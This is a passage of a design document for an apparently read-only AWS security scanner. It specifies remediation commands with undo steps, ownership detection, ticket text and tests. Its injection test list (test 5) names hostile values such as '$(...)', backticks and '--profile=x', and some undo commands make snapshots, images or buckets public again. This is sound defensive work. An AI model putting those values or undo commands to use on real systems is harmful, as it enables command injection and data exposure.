- **Code:** `permissions_boundary` in `aws_iam_role` and `aws_iam_user`, `PermissionsBoundary`. **Console:** the role, Permissions boundary.

### 7.16 `require-mfa`

Only the user, with the device in hand, can finish this. So "Make the change" has steps by hand: sign in as that user, Security credentials,
Assign MFA device, best a passkey or a security key. Undo: remove it on the same page.

```bash
# look and confirm. The list has a device
aws iam list-mfa-devices --user-name 'USER'
```

- **Copy:** `iam ListMFADevices`, one row more.
- **Traps:** whoever may call `iam:DeactivateMFADevice` takes it off first. It doesn't protect access keys. A user that only programs use
  needs no password at all.
- **Code:** none. **Console:** the user, Security credentials.

### 7.17 `remove-public-statement` and 7.18 `remove-outsider-statement`

```bash
# look. Keep the file
aws s3api get-bucket-policy --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT' --query Policy --output text > before-ID.json
# fix
aws s3api put-bucket-policy --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT' --policy file://after-ID.json
# fix, when it was the only line
aws s3api delete-bucket-policy --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT'
# undo
aws s3api put-bucket-policy --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT' --policy file://before-ID.json
# confirm. IsPublic is false, or there is no policy any more
aws s3api get-bucket-policy-status --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT'
```

- **Copy:** `s3 GetBucketPolicy`, this line.
- **Traps, public line:** "everyone" includes your own roles, so something inside may have relied on it. A website or a download page
  stops. A bucket marked `website` gets no fix in front. The undo is refused while "block public access" is on. Public through an access list
  instead of a policy: only `block-public-access` is offered.
- **Traps, outsider:** it may be a partner who should have access, so the card shows the account number and says "Do you know this account?".
  Your own other account: add it to `own_accounts`, change nothing. If they need it: name one role of theirs instead of the whole account.
- What someone copied stays copied, in both cases.
- **Code:** the statement in `aws_s3_bucket_policy`, or the whole resource. `AWS::S3::BucketPolicy`. **Console:** the bucket, Permissions,
  Bucket policy.

### 7.19 `block-public-access`

```bash
# look. NoSuchPublicAccessBlockConfiguration means: nothing was set
aws s3api get-public-access-block --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT'
# fix
aws s3api put-public-access-block --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT' --public-access-block-configuration 'BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true'
# undo, when nothing was set before. Otherwise the fix command with the four old values
aws s3api delete-public-access-block --bucket 'BUCKET' --expected-bucket-owner 'ACCOUNT'
# confirm: the look again. Four times true
```

- **Copy:** `s3 GetPublicAccessBlock`.
- **Traps:** never stops a role of the same account (see the lab). While the public line is still there, partners in other accounts are shut
  out too (case 129), and when the line goes they get in again. Best is both: first the switch, then the line. The switch for the whole
  account hits every bucket, so it is only mentioned.
- **Code:** the four values in `aws_s3_bucket_public_access_block`, and the public policy out in the same change, or building it fresh fails.
  `PublicAccessBlockConfiguration`. **Console:** the bucket, Permissions, Block public access.

### 7.20 `unshare-snapshot`

```bash
# look
aws ec2 describe-snapshot-attribute --region REGION --snapshot-id 'SNAPSHOT' --attribute createVolumePermission
# fix, public. For one account: --user-ids 'OTHER' instead of --group-names all
aws ec2 modify-snapshot-attribute --region REGION --snapshot-id 'SNAPSHOT' --attribute createVolumePermission --operation-type remove --group-names all
# undo
aws ec2 modify-snapshot-attribute --region REGION --snapshot-id 'SNAPSHOT' --attribute createVolumePermission --operation-type add --group-names all
# confirm: the look again. Neither "all" nor the account is in the list
```

```bash
# look, a database snapshot. Clusters: describe-db-cluster-snapshot-attributes, modify-db-cluster-snapshot-attribute
aws rds describe-db-snapshot-attributes --region REGION --db-snapshot-identifier 'DBSNAPSHOT'
# fix, with account check
aws rds modify-db-snapshot-attribute --region REGION --db-snapshot-identifier 'DBSNAPSHOT' --attribute-name restore --values-to-remove all
# undo, with account check
aws rds modify-db-snapshot-attribute --region REGION --db-snapshot-identifier 'DBSNAPSHOT' --attribute-name restore --values-to-add all
# confirm: the look again
```

- **Copy:** `ec2 DescribeSnapshotAttribute`, `rds DescribeDBSnapshotAttributes`.
- **Traps:** copies stay with whoever made them. If it was public, treat what's inside as seen, and change the logins in it. An encrypted
  one was shared together with its key: that line in the key's policy should go too. An image can bring the same data out (`unshare-image`).
- **Code:** `aws_snapshot_create_volume_permission`, `shared_accounts` in `aws_db_snapshot`. A *public* disk snapshot can't be written in
  Terraform, so someone did it by hand. **Console:** the snapshot, Actions, Modify permissions.

### 7.21 `unshare-image`

```bash
# look
aws ec2 describe-image-attribute --region REGION --image-id 'IMAGE' --attribute launchPermission
# fix, public. For one account: Remove=[{UserId=OTHER}]
aws ec2 modify-image-attribute --region REGION --image-id 'IMAGE' --launch-permission 'Remove=[{Group=all}]'
# undo
aws ec2 modify-image-attribute --region REGION --image-id 'IMAGE' --launch-permission 'Add=[{Group=all}]'
# confirm: the look again
```

- **Copy:** `ec2 DescribeImageAttribute`.
- **Traps:** the snapshots under it can be shared on their own. Copies stay, and servers that others started from it keep running. Groups in
  your other accounts that start from it can't start new servers.
- **Code:** `aws_ami_launch_permission`. **Console:** the image, Actions, Edit AMI permissions.

### 7.22 `move-login-to-secret`

Steps by hand, because the order matters and a login must never stand in a command:

1. **Change the login first,** where it is valid. It could be read, so moving the old one hides nothing.
2. Put the new one into Secrets Manager, in the console or from a file, never typed into a command.
3. Let the one role that needs it read that one secret.
4. Change the program so that it reads the secret when it starts.
5. Take the old value out of the setting.
6. Scan again.

- **Copy:** the found login leaves `ec2 DescribeInstanceAttribute` (start script), `ec2 DescribeLaunchTemplateVersions` or `lambda ListFunctions`.
- **Traps:** a start script can only be changed while the server is stopped. Old template versions and published function versions keep the
  old text. The Lambda command for settings replaces *all* variables, so leaving one out deletes it. Terraform's state file holds secret
  values as plain text. Whoever has the role can still read the new secret, and the note says so.
- **Code:** `aws_secretsmanager_secret`, but the value not in the code. **Console:** Secrets Manager, Store a new secret.

### Links to the AWS console (`fixes/links.py`)

AWS doesn't document these addresses. They were tried without signing in on 2026-12-24. Every value is URL-encoded, the host is fixed.

| Kind | Address after `https://` |
|---|---|
| Server | `REGION.console.aws.amazon.com/ec2/home?region=REGION#InstanceDetails:instanceId=INSTANCE` |
| Security group | `REGION.console.aws.amazon.com/vpc/home?region=REGION#SecurityGroup:groupId=SG`. A single rule has no address of its own, so its ID stands beside |
| Snapshot | `REGION.console.aws.amazon.com/ec2/home?region=REGION#Snapshots:snapshotId=SNAPSHOT` |
| Launch template | `REGION.console.aws.amazon.com/ec2/home?region=REGION#LaunchTemplateDetails:launchTemplateId=TEMPLATE` |
| Role, policy | `console.aws.amazon.com/iam/home#/roles/details/ROLE`, `.../policies/details/POLICY_ARN` |
| Bucket | `console.aws.amazon.com/s3/buckets/BUCKET` |
| Database | `REGION.console.aws.amazon.com/rds/home?region=REGION#database:id=DATABASE;is-cluster=false` |
| Stack | `REGION.console.aws.amazon.com/cloudformation/home?region=REGION#/stacks/stackinfo?stackId=...` |
| Everything else with an ARN | `console.aws.amazon.com/go/view?arn=...` |

A link opens in whatever account the browser is signed in to. So account and region always stand next to it.

## 8. Who manages it (`fixes/owner.py`)

If Terraform's code still says "open to the world", the next run opens it again. So we look for signs, from top to bottom, and stop at
the first certain one.

| # | Sign | The card says | How sure |
|---|---|---|---|
| 1 | Tag `aws:cloudformation:stack-name` | "Managed by the CloudFormation stack app-prod" | certain, nobody can set tags that start with `aws:` |
| 2 | `cloudformation DescribeStackResources` knows the ID | same | certain |
| 3 | Tag `aws:autoscaling:groupName` on a server | "Made by the group acme-web. Change its launch template, or the next server has the same problem" | certain |
| 4 | CloudTrail: the last change came from a program that calls itself Terraform or Pulumi | "Terraform seems to manage this: it made the last change on 3 December" | likely. The caller chooses this text, and it goes back 90 days |
| 5 | CloudTrail: `sessionCredentialFromConsole` | "Last changed by hand, in the console" | likely |
| 6 | Description "Managed by Terraform", or a name like `terraform-2026...` | "Terraform seems to manage this: the group has its standard description" | likely. It says who made it, not who looks after it today |
| 7 | Tags like `ManagedBy` or `git_file` | "Terraform seems to manage this, says the tag ManagedBy" | likely, anyone can change them |
| 8 | Nothing | "We found no sign that code manages this. That doesn't prove it was made by hand" | no sign |

| Then | |
|---|---|
| Terraform | The Terraform tab opens first. "Change it there, or the next run puts it back" |
| CloudFormation | The card names the property. "A change by hand stays until a later update of the stack puts the old setting back" |
| By hand, no sign | The Command tab opens first. No sign: "If code manages this, change the code too" |

- The three calls (`DescribeSecurityGroupRules`, `DescribeStackResources`, `LookupEvents`) are batch `fix` in the catalogue. They are asked
  after the last round, only for things that a shown fix touches.
- `LookupEvents` allows one call every two seconds for us, so only when signs 1 to 3 are missing, and at most 20 per scan.
- Changes to IAM stand in the history of us-east-1, wherever the server is.
- Refused calls give "no sign", with the reason. Never "by hand".

## 9. Will it break something?

| What we know | We say | We never say |
|---|---|---|
| Use was seen | "In use: the role was last used on 20 December. Narrow it, don't remove it" | |
| We looked and saw nothing | "No use seen in the last 400 days". The number comes from the source. At 90 days we add "A yearly job would not show up" | "Unused" |
| We can't see it | "We can't tell whether the app reads this bucket. Ask its owner" | "Safe to remove" |

| Question | Where we look | What it can't tell |
|---|---|---|
| What else uses this group? | `ec2 DescribeNetworkInterfaces` | |
| Who else has this policy? | `iam GetAccountAuthorizationDetails` | |
| When was the role last used? | `RoleLastUsed` in the same reply, up to 400 days | For what |
| When was the key last used? | `iam GetAccessKeyLastUsed` | Who used it |
| Is there another way in than SSH? | `ssm DescribeInstanceInformation`, `Online` | Whether people may use it |
| Does a load balancer need the port? | Its target groups | |
| Who uses this port? Does the app read this bucket? | Nowhere, with read-only access | We say so |

For the most common case, a role that can read a bucket, we usually **can't** tell. The card says it openly. "Which services did this
role use" would help (`iam:GenerateServiceLastAccessedDetails`), but that call starts a report and isn't in our list. Look at it after step 23.

The words safe, secure, unused, harmless, guaranteed, "no risk" and "won't break" are in no text. A test searches for them.

## 10. Text for code and tickets

### Terraform

Version 1 doesn't see the person's files. So it shows a short example of the lines that change, `-` and `+`, with `YOUR_NAME` where only
they know the name. Security group rules come in two styles, and mixing them makes Terraform overwrite its own rules. So the tab shows both and
says "Use the one your file already has":

```diff
 resource "aws_vpc_security_group_ingress_rule" "YOUR_NAME" {   # rules on their own
-  cidr_ipv4   = "0.0.0.0/0"
+  cidr_ipv4   = "203.0.113.0/24"
   from_port   = 22
```

```diff
 resource "aws_security_group" "YOUR_NAME" {                    # rules inside the group
-  ingress {
-    from_port   = 22
-    to_port     = 22
-    protocol    = "tcp"
-    cidr_blocks = ["0.0.0.0/0"]
-  }
+  ingress = []        # only if this was the last one. Without it Terraform leaves the rule where it is
```

- To remove a rule that stands on its own, delete the whole block. Older code uses `aws_security_group_rule`.
- Never a new file next to the old one: then two places own the same thing.
- Values go through section 6 here too. A name that isn't allowed there isn't printed here either.
- We never ask for the state file. It holds logins in plain text.

### Ticket (`fixes/ticket.py`)

```text
Close three ports of `acme-payments-api-sg` to the internet

Why       Someone on the internet can get to `acme-customer-records-prod` through the server `acme-payments-api-prod-01`.
          That needs a stolen key, a weak login or a flaw in what listens there. AWS settings can't show whether there is one.
Where     Account 111122223333, eu-central-1, sg-0a1b2c3d4e5f60001
Change    Remove the inbound rules for ports 22, 3306 and 8080 from 0.0.0.0/0 (IDs: ...)
Closes    2 of the 3 paths we found, tested on a copy. Stays open: the public bucket `acme-payments-backups-prod`
Look out  acme-db and acme-alb use the same group. We can't see who uses these ports
Owner     Terraform seems to manage this. Change the code, or the next run puts the rules back
Commands  Look first, change, undo, check
Read      25 December 2026, 14:02, by CloudSentinel
```

- Names stand in code marks, without backticks and control characters, at most 128 characters. So a name can't become a link, a picture or
  an `@mention`.
- Next to the button: "This text shows a hole. Don't put it in a public tracker."
- Only text to copy. We don't connect to a tracker in version 1.

## 11. The five states of a fix

"I made this change" sets the mark `i_fixed_it` on every path that the fix closes, with the fix's ID as value. A click never makes anything
"closed". Only a scan that *read the setting* can. The words on the screen are in 11, section 6.8.

| State | Rule |
|---|---|
| Open | The path is in the newest result |
| Changed, not confirmed | Marked, and the settings that the fix touches weren't read since the mark |
| Confirmed closed | They were read after the mark, none was refused, and the path is gone |
| Can't confirm | One of them was refused or failed, or the scan stopped early |
| Came back | It was gone in an earlier result and is there again |

- The next scan reads everything behind a path of the last result again, whatever its age (07, section 13). So a fix from three minutes ago
  is seen.
- Marked, but still there: state "Open", with "Still open. This is what we still see: ...", and "It can take AWS a few minutes to show a
  change". IAM and EC2 both show changes late.
- `state()` is a small function without a database, so step 19 can test it with five saved stories. Real scans feed it from step 20 on.

## 12. Why there is no "Fix it" button

| Reason | |
|---|---|
| Our role can't change anything | That is the promise on the first screen. A stolen copy of the tool can look, not break |
| Automatic fixes of others went wrong | AWS's own solution removed a valid rule next to the bad one. Prowler's fixer once deleted a whole bucket policy (research, sections 1.6 and 2) |
| Code puts it back | A button that changes AWS behind Terraform's back lasts until the next run |
| We can't see use | The person who knows whether the app needs it is the one who should press Enter |
| We read text that others wrote | With write access, a crafted name would be worth much more to an attacker |

**We also don't use:** CloudFormation quick links (they make new things, they can't change existing ones, and they are a known trick for
phishing), links to public runbooks (anyone can publish one), and prefilled links to trackers.

**What a later version could do,** in this order, each one its own decision:

1. **A patch file.** The person points at a folder with their Terraform code. We find the block, write the change in the file's own style and
   save a `.patch`. Nothing leaves the computer.
2. **A pull request** on the person's own repository, with their own token, for one repository. The text has the trial's result. We never
   merge, never open one in a public repository (it would announce the hole), and never run `terraform plan` on code we don't know, because
   that can run code.
3. **A separate write role,** only if people ask for it: one per kind of change, in their account, never the role that reads. It saves the old
   value first and asks every time.

## 13. Edge cases

| Case | What happens |
|---|---|
| The rule covers a range or all traffic | The title names all of it, because all of it stops |
| The rule's source is a shared address list (`pl-...`) | The rule goes. The list is never changed, others use it |
| The door is a load balancer | The fix is at the balancer's group, and never in front (section 4) |
| The group belongs to another account (shared network) | No command: "This belongs to account 444455556666. Its owner has to change it" |
| A program of AWS made the group (EKS, load balancer controller) | It puts the rule back. The card says which program, from the tags |
| Rule ID or snapshot no longer exists | AWS says "not found". The card says: "Already gone? Scan again" |
| The policy changed since we read it | See 7.8. Old facts: "Scan again first" |
| The role gets the permission from three places | All three change, or the trial says it stays open |
| The new policy text is too long for AWS | We count first. Too long: no command, and why |
| The person's organization forbids the change | AWS refuses. Nothing happened. The card can't know this before |
| The person pastes with the scanner's own sign-in | "Access denied". The card says beforehand: "Use your own sign-in, ours can only read" |
| An old AWS CLI | "Unknown options", nothing happens. The card names the version we checked with |
| Two fixes for the same setting (close and limit) | Trying both at once: the later one in section 7 is skipped, and the row says so |
| Two people fix at the same time | Each command names a rule ID or saves the old text first. The next scan tells what is true |
| A fix makes a confirmed path "possible" | Counts as left |
| The path rests on an assumption | The assumption can't be fixed, only the settings around it |
| The attacker is already in | Every door fix says: "This doesn't remove someone who is already inside" |
| Result from an older scan is open | Trials are off (11), commands are hidden |
| Another part of AWS (China, GovCloud) | ARNs don't fit the patterns: no commands, no links. Version 1 says so |
| A path nobody can fix (service role, partner's account) | "There is no ready command for this one", with the owner |

## 14. Files and functions

| File | Functions | Step |
|---|---|---|
| `fixes/base.py` | `Template`, `TEMPLATES`, `candidates(paths, findings, picture) -> list[Fix]`, `front(fixes, paths) -> list[str]`, `state(mark, path, replies, seen_before) -> State` | 19 |
| `fixes/trial.py` | `Copy` (`reply`, `edit`, `changed`), `try_fixes(known, changes, again) -> Trial`, `only_named(copy, places)`, `taken_back(fix, seen)`, `together(path, fixes, again)` | 19 |
| `fixes/policy.py` (new) | `take_out(document, line, action, thing) -> (document, how)`, `as_file(document) -> str`, `size(document)` | 19 |
| `fixes/commands.py` | `PATTERNS`, `value(kind, text)`, `cmd(...)`, `with_account_check(account, line)`, `file_names(fix_id)` | 19 |
| `fixes/links.py` | `console(thing) -> Link \| None` | 19 |
| `fixes/owner.py` | `managed_by(thing, picture) -> ManagedBy`, `use_seen(fix, picture) -> str`, `asks_for(fixes) -> set[Ask]` | 19 |
| `fixes/ticket.py` | `ticket(fix, path, as_of) -> str`, `plain(name) -> str` | 19 |
| `fixes/templates/network.py` | `close-port`, `limit-port`, `vpc-block-public-access`, then `close-db-port` | 19, 25 |
| `fixes/templates/server.py` | `detach-role`, `require-imdsv2`, then `pin-template-version` | 19, 26 |
| `fixes/templates/identity.py` | `remove-permission`, `limit-permission`, then the other seven | 19, 22, 23, 24 |
| `fixes/templates/bucket.py` | `remove-public-statement`, `block-public-access`, then `remove-outsider-statement` | 19, 24 |
| `fixes/templates/sharing.py`, `login.py` | `unshare-snapshot`, `unshare-image`, `move-login-to-secret` | 25 |

```python
class Template(Protocol):
    name: str; kind: str; front: bool                        # front=False: never in front
    taken_back_by: tuple[str, ...]                           # section 7, last column
    def find(self, step: Step, picture) -> list[Params]      # candidates, from the proof of one step
    def change(self, copy: Copy, p: Params) -> None          # the same change on the copy
    def places(self, p: Params) -> list[Place]               # ask and pointer that may differ afterwards
    def words(self, p: Params, picture) -> Words             # title, note, also_changes
    def commands(self, p: Params) -> Commands | None
    def terraform(self, p: Params) -> str | None
```

`fixes` may import `answers`, `ids`, `iam`, `network.addresses`, `account`, `engine.result` and `collect.asks`. Never `aws`, `store`,
`scan` or `api`.

## 15. Tests

1. **Every template on every fitting lab variant** (44 in `reference/twins.py`, more with each batch): the path is gone, or stays as the table of
   expected results says. Nothing new opened. Only the named places changed.
2. **What we tried is what we print.** `tests/fixes/fake_aws.py` understands the write commands of section 7. It runs the *printed text*
   against the saved replies. The result must equal the trial's copy. Otherwise we would test one change and hand over another. This is the
   most important test here.
3. **There and back.** Fix, then undo, through the same stand-in: the replies are as before, apart from new rule IDs.
4. **The real CLI reads every command** without sending: `--generate-cli-skeleton output`, made-up login, empty home folder, address
   `127.0.0.1:9`. For eight of the 70 commands the CLI's own sample reply breaks its rules, so there the options are compared with
   boto3's list. Skipped where no `aws` is installed.
5. **Hostile names** (Hypothesis, plus a fixed list): quotes, `$(...)`, backticks, line breaks, `--profile=x`, `file://`, look-alike letters, text
   that turns direction, 10,000 characters. Either there is no command, or bash and zsh hand the value to a stand-in `aws` as exactly one
   piece, unchanged. Same names in tickets, links and Terraform text.
6. **Account check** in bash and zsh: right account, wrong account, no sign-in.
7. **Lab numbers** of section 3, and all combinations of the lab's fixes, equal `reference/fixes.py`.
8. **Taken back:** a role that may delete its own boundary. The fix must not count as closing.
9. **Words:** none of the forbidden words, no more than three sentences in a note.
10. **States:** changed and read, changed and refused, changed and still there, came back, never marked and gone, scan stopped early.
11. **Order:** the same input in another order gives the same fixes, IDs and bytes.
12. **Broken on purpose** (`tools/break_fixes.py`), each must make a test fail: forget IPv6, forget the second group, `match` instead of
    `fullmatch`, double quotes, no account check, "possible" counts as closed, Deny line without the thing, undo in the wrong order.

Against AWS: only the owner, only in the lab account, one command at a time: `close-port`, `limit-port`, `remove-permission`,
`remove-public-statement`, `block-public-access`, each with its undo.

## 16. Order of building

Step 19 has three pieces, each with its own yes. They fit the pieces in 11.

| Piece | Backend | Screen |
|---|---|---|
| 19a | `base`, `trial`, `policy`, and `change` for the nine templates of batch 1. `POST /try` | Switches, the light on the map |
| 19b | `commands`, `links`, `owner`, `ticket`, the words and commands of the nine. The three calls for fix texts | The fix in the sheet |
| 19c | `state` | The five states |

| Step | New templates | Used again |
|---|---|---|
| 19 | `close-port`, `limit-port`, `vpc-block-public-access`, `detach-role`, `require-imdsv2`, `remove-permission`, `limit-permission`, `remove-public-statement`, `block-public-access` | |
| 22 | `remove-admin`, `deactivate-key`, `remove-trust` | `remove-permission`, `limit-permission` |
| 23 | `limit-pass-role`, `add-boundary`, `require-mfa` | `remove-permission` |
| 24 | `add-trust-condition`, `remove-outsider-statement` | `remove-trust`, `remove-public-statement`, `block-public-access`, `remove-permission`, `limit-permission` |
| 25 | `close-db-port`, `unshare-snapshot`, `unshare-image`, `move-login-to-secret` | `deactivate-key`, `remove-permission`, `limit-permission` |
| 26 | `pin-template-version` | `close-port`, `remove-permission`, `limit-pass-role` |
| 27 | none | `limit-pass-role` |

## 17. Done when

**Step 19**
- [ ] The lab gives the numbers of section 3 and the order of section 4.
- [ ] For every template: what is printed is what was tried (test 2), and the undo brings back the old state (test 3).
- [ ] The CLI reads every command. No hostile name gets into a command, a link, a ticket or Terraform text.
- [ ] Commands for things that only have a name don't run in the wrong account.
- [ ] A fix that opens something, can be taken back, or leaves the path "possible" is never in front.
- [ ] No text says safe, secure or unused. Where we can't see use, the card says so.
- [ ] Every card shows account, region, time of reading, what stays open and what else changes.
- [ ] A click on "I made this change" never shows "closed".
- [ ] Every rule broken on purpose is noticed.
- [ ] The owner ran five fixes and their undo in the lab account, and the next scan said the right thing each time.

**Steps 22 to 26**
- [ ] Every name in `stop:` of the new steps has a template, with all rows of section 7.
- [ ] Tests 1 to 5 cover the new templates.
- [ ] What section 7 calls "not tested" was tried by the owner, and this file says what came out.
